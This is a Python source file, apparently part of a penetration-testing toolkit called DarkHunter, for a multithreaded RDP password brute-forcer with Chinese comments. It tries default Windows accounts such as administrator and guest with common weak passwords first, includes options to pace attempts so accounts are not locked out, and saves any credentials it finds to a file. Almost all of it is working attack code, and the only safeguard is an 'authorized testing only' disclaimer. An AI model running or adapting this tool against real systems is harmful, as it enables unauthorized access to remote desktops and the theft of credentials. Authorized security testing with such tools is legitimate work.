#!/usr/bin/env python
# -*- coding: utf-8 -*-
"""
@Project : DarkHunter
@File : rdp_brute.py
@Author : 星澄河阮 / @Time : 2026/6/29
@脚本说明 :
============================================================================
RDP 弱口令爆破工具 (走 rdpy 库, NLA + CredSSP/NTLM)
仅限授权测试使用 — 未经授权对系统进行攻击属违法行为。
============================================================================

【环境要求】
  Python 3.8+
  第三方依赖: rdpy>=1.3 (pip install rdpy, 含 NLA/NTLM 协商)
  P0 不实现 RDP 协议栈 (完整 NTLMv2 协商成本过高), 接受外部库依赖。

【核心特性】
  - 走 rdpy 库 + NLA (CredSSP/NTLM)
  - **不挂 WAF 探测** — RDP 多包握手, TCP 分片无意义
  - 4 件套: --output / -v / --quiet / --no-color (与 mysql/redis/smb 一致)
  - 库缺失 graceful 退化: main() 启动期 sys.exit(2) 提示 pip install rdpy

【典型使用】
  1) 默认:           python rdp_brute.py -H 192.168.88.66 -U users.txt -PASS pass.txt
  2) 内网高速:        python rdp_brute.py -H 88.66 -t 20
  3) 慢网:            python rdp_brute.py -H target -t 5 --timeout 15 --delay 0.2
  4) 自动化落盘:      python rdp_brute.py -H 88.66 -U users.txt -PASS pass.txt --output hit.txt
"""
from __future__ import annotations

import argparse
import logging
import os
import sys
from pathlib import Path

from tools.dict_loader import load_lines
from tools.net_utils import precheck_port
from tools.brute_runner import run_brute
from tools.result_writer import mask_credential, save_result
from setting.color import env_disables_color

# L3:日志配置走顶层入口 (dispatch + 直接运行都幂等)
from darkhunter.logging_setup import configure_root_logger

configure_root_logger()
logger = logging.getLogger(__name__)

MAX_ERRORS_DEFAULT = 100

# === 字典优先级 (与 smb_brute 对齐, Windows 域控高频) ===
PRIORITY_USERS = (
    'administrator',   # Windows 域控默认管理员
    'admin',           # 通用管理员
    'guest',           # 公共账号
    'root',            # 通用 root
    'test',            # 测试账户
    'user',            # 通用用户
    'rdp',             # 部分 RDP-only 账户
    'default',         # 部分 NAS 默认
)
PRIORITY_PASSES = (
    '',                # 空密码 (极少见)
    'password',        # Top 弱口令
    '123456',          # Top 1
    'admin',           # 同 username
    '12345',           # Top 数字
    'administrator',   # 同 username
    'abc123',          # 字母数字
    'qwerty',          # 键盘序列
    '12345678',        # 8 位数字
    'Password1',       # 复杂度合规默认
    'P@ssw0rd',        # 复杂度要求下的常见
    'Welcome1',        # 微软常见默认
)


def _check_rdpy_available() -> None:
    """main() 启动期硬性检查 rdpy; 缺失则 sys.exit(2) + 提示安装."""
    try:
        from rdpy.protocol.rdp.rdp import RDPClient  # noqa: F401
    except ImportError:
        logger.error(
            "RDP 协议层需要 rdpy, 当前环境未安装。"
            "请运行: pip install rdpy>=1.3"
        )
        sys.exit(2)


def _validate_runtime_args(args) -> None:
    """startup 参数校验 (与 smb/mysql/redis_brute 对齐)."""
    if args.threads < 1:
        logger.error(f"--threads 必须 >= 1, 实际 {args.threads}")
        sys.exit(2)
    if args.timeout <= 0:
        logger.error(f"--timeout 必须 > 0, 实际 {args.timeout}")
        sys.exit(2)
    if args.delay < 0:
        logger.error(f"--delay 必须 >= 0, 实际 {args.delay}")
        sys.exit(2)
    if args.max_errors < 1:
        logger.error(f"--max-errors 必须 >= 1, 实际 {args.max_errors}")
        sys.exit(2)


def _validate_output_path(path) -> None:
    """--output 父目录 pre-check."""
    if path is None:
        return
    parent = Path(path).parent
    if str(parent) and not parent.is_dir():
        logger.error(f"--output 父目录不存在: {parent}")
        sys.exit(2)


def _ensure_stderr_handler() -> None:
    """idempotent basicConfig — 直接运行 + dispatch 模式都不挂重复 handler."""
    os.environ.setdefault("PYTHONIOENCODING", "utf-8")
    for stream in (sys.stderr, sys.stdout):
        try:
            if hasattr(stream, "reconfigure"):
                stream.reconfigure(encoding="utf-8", errors="replace")
        except Exception as e:
            logger.debug(f"stream reconfigure utf-8 failed (codepage stays default): {type(e).__name__}: {e}")
    root = logging.getLogger()
    if not any(isinstance(h, logging.StreamHandler) and getattr(h, 'stream', None) is sys.stderr
               for h in root.handlers):
        logging.basicConfig(
            level=logging.INFO,
            format="%(message)s",
            stream=sys.stderr,
        )


def _set_log_level(args) -> None:
    """按 --verbose / --quiet / 默认 三档调 root logger level."""
    if args.quiet:
        logging.disable(logging.CRITICAL)
    elif args.verbose:
        logging.getLogger().setLevel(logging.INFO)
    else:
        logging.getLogger().setLevel(logging.WARNING)


def _try_rdp_with_delay(host, port, user, password, timeout, delay):
    """try_rdp_login 的薄包装, 显式接 delay (per-worker jitter 在协议层内部)."""
    from brute.tools.rdp_utils import try_rdp_login
    return try_rdp_login(host, port, user, password, timeout=timeout, delay=delay)


def scan_target(host, port, users, passwords, threads=10, timeout=10, delay=0,
                max_errors=MAX_ERRORS_DEFAULT, quiet=False):
    """多线程爆破单个目标, 返回 [(user, password), ...] (走通用 run_brute).

    RDP 不挂 WAF 探测 (短连接 + 多包握手), 但 run_brute 仍走单主机 4 件套。
    """
    if not precheck_port(host, port, timeout=timeout):
        logger.error(f"[-] {host}:{port} 端口不可达或未开放")
        return []

    ordered_users = list(PRIORITY_USERS) + [u for u in users if u not in PRIORITY_USERS]
    ordered_passes = list(PRIORITY_PASSES) + [p for p in passwords if p not in PRIORITY_PASSES]

    tasks = [(host, port, user, pwd, timeout, delay)
             for user in ordered_users
             for pwd in ordered_passes]

    def _submit_login(h, p, u, pw, t, d):
        return _try_rdp_with_delay(h, p, u, pw, t, d)

    ret = run_brute(
        try_login=_submit_login,
        tasks=tasks,
        threads=threads, max_errors=max_errors,
        host_port_label=f"{host}:{port}",
        suppress_print=quiet,
    )
    return [(t[2], t[3]) for t in ret["found"]]


def build_parser() -> argparse.ArgumentParser:
    """构建 argparse parser (供 darkhunter dispatcher 复用, --help 自动彩色渲染).

    注意: rdp-brute **不暴露 --waf-mode / --no-split-handshake** (RDP 多包复杂, 无意义).
    """
    parser = argparse.ArgumentParser(
        prog="rdp-brute",
        description="RDP 弱口令爆破工具 (rdpy 库, NLA + NTLM, 仅限授权测试)",
        epilog=(
            "示例 (推荐配置):\n"
            "  1) 默认:           python rdp_brute.py -H 192.168.88.66 -U users.txt -PASS pass.txt\n"
            "  2) 内网高速:        python rdp_brute.py -H 88.66 -t 20\n"
            "  3) 慢网:            python rdp_brute.py -H target -t 5 --timeout 15 --delay 0.2\n"
            "  4) 自动化落盘:      python rdp_brute.py -H 88.66 -U users.txt -PASS pass.txt --output hit.txt"
        ),
        formatter_class=argparse.RawDescriptionHelpFormatter,
    )
    parser.add_argument("-H", "--host", required=True, help="目标 IP")
    parser.add_argument("-p", "--port", type=int, default=3389,
                        help="RDP 端口 (默认 3389)")
    parser.add_argument("-U", "--users", default="users.txt", help="用户名字典文件")
    parser.add_argument("-PASS", "--passwords", default="passwd.txt", help="密码字典文件")
    parser.add_argument("-t", "--threads", type=int, default=10,
                        help="并发线程数 (默认 10; 内网推荐 20, WAN 推荐 5)")
    parser.add_argument("--timeout", type=int, default=10,
                        help="连接超时秒数 (默认 10; RDP 协商+auth 需 5-15s)")
    parser.add_argument("--delay", type=float, default=0,
                        help="每次尝试间隔秒数 (默认 0; 推荐 0.2-0.5 防账户锁定)")
    parser.add_argument("--max-errors", type=int, default=MAX_ERRORS_DEFAULT,
                        help=f"连续协议错误上限 (默认 {MAX_ERRORS_DEFAULT})")
    # 注意: 不暴露 --waf-mode / --no-split-handshake (RDP 多包复杂, WAF 探测无意义)
    parser.add_argument("--output", help="保存发现的弱口令到文件 (POSIX 0600 / Windows icacls)")
    parser.add_argument("-v", "--verbose", action="store_true", help="显示 INFO 进度日志")
    parser.add_argument("--quiet", action="store_true", help="完全静音 (logging.disable CRITICAL)")
    parser.add_argument("--no-color", action="store_true",
                        help="关闭 ANSI 颜色 (也可通过 NO_COLOR=1 环境变量)")
    parser.add_argument("--report", choices=["html", "json", "md"], default=None,
                        help="扫描后自动生成报告 (html/json/md, 默认不生成, 保持向后兼容)")
    return parser


def main() -> int:
    """CLI 入口.

    :return: 退出码 (0 成功/无命中, 1 落盘错, 2 参数错/缺依赖).
    """
    _ensure_stderr_handler()
    parser = build_parser()
    args = parser.parse_args()

    if args.no_color or env_disables_color():
        try:
            from setting.color import set_enabled
            set_enabled(False)
        except Exception as e:
            logger.debug(f"setting.color.set_enabled(False) failed (color stays default): {type(e).__name__}: {e}")

    _set_log_level(args)
    _validate_runtime_args(args)
    _validate_output_path(args.output)

    # rdpy 启动期硬性检查 (graceful 退化提示)
    _check_rdpy_available()

    if not Path(args.users).is_file():
        logger.error(f"用户字典文件不存在: {args.users}")
        sys.exit(2)
    if not Path(args.passwords).is_file():
        logger.error(f"密码字典文件不存在: {args.passwords}")
        sys.exit(2)

    users = load_lines(args.users)
    if not users:
        logger.error("用户字典为空或不存在")
        sys.exit(2)
    passwords = load_lines(args.passwords)
    if not passwords:
        logger.error("密码字典为空或不存在")
        sys.exit(2)

    creds = scan_target(
        args.host, args.port, users, passwords,
        threads=args.threads, timeout=args.timeout,
        delay=args.delay, max_errors=args.max_errors,
        quiet=args.quiet,
    )

    if creds and args.output:
        try:
            for u, p in creds:
                save_result(args.output, f"{args.host}:{args.port} 用户名:{u} 密码:{mask_credential(p)}")
            logger.info(f"结果已保存至 {args.output}")
        except OSError as e:
            logger.error(f"落盘失败: {e}")
            sys.exit(1)

    # === --report opt-in: 落盘后生成报告 (P0-3) ===
    if getattr(args, 'report', None):
        try:
            from tools.report_generator import generate_report
            import time as _time  # Path 走文件顶部 from pathlib import Path (P1-3 v2.2.0 修 UnboundLocalError)
            _end_time = _time.strftime('%Y-%m-%d %H:%M:%S')
            _target = getattr(args, 'host', None) or str(args)
            _metadata = {
                'tool': 'rdp-brute',
                'target_range': str(_target),
                'operator': os.environ.get('USERNAME') or os.environ.get('USER') or 'unknown',
                'scan_start_time': getattr(args, '_start_time', _end_time),
                'scan_end_time': _end_time,
            }
            _output_path = Path(args.output).with_suffix(f'.{args.report}')
            generate_report(
                results_dir=Path(args.output).parent,
                output_path=_output_path,
                fmt=args.report,
                metadata=_metadata,
            )
            print(f"[+] 报告已生成: {_output_path}")
        except Exception as e:
            logger.warning(f"[--report] 报告生成失败 (不阻断主流程): {e}")

    return 0


if __name__ == "__main__":
    sys.exit(main())
